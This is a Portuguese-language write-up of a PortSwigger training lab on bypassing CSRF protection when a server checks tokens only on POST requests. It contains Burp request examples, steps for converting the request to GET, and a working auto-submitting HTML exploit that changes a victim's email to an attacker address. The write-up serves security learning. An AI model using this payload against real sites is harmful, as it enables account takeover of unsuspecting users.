# Lab 02 — CSRF Where Token Validation Depends on Request Method

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method
**Categoria:** CSRF

## Objetivo

Criar exploit CSRF que altere o e-mail da vítima bypassando a validação de token via mudança de método HTTP.

## Vulnerabilidade

A aplicação valida o token CSRF apenas em requisições POST. Ao converter para GET, a validação é completamente ignorada. Isso permite CSRF passando os parâmetros via query string.

**Verificação no Burp:**
```
# Requisição original (bloqueada com token errado):
POST /my-account/change-email
csrf=TOKEN_ERRADO&email=teste@teste.com
→ Resposta: 400 Invalid CSRF token

# Requisição convertida para GET (aceita sem token):
GET /my-account/change-email?email=teste@teste.com
→ Resposta: 302 Redirection (sucesso!)
```

## Passos para resolver

1. No Burp Repeater, capturar POST de mudança de e-mail
2. Clicar com botão direito → "Change request method" para converter para GET
3. Remover o parâmetro `csrf` da query string
4. Confirmar que a requisição GET funciona sem token
5. Montar exploit e entregar à vítima

## Exploit / Payload

```html
<html>
  <body>
    <form action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email"
          method="GET">
      <input type="hidden" name="email" value="pwned@attacker.com">
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

## Por que funciona

A implementação do servidor verifica o token CSRF apenas no fluxo de processamento de requisições POST. Quando o mesmo endpoint recebe uma requisição GET com os parâmetros na query string, o código de validação do token simplesmente não é executado, aceitando a ação sem qualquer verificação de autenticidade. O navegador inclui o cookie de sessão da vítima automaticamente, tornando a requisição válida do ponto de vista de autenticação.
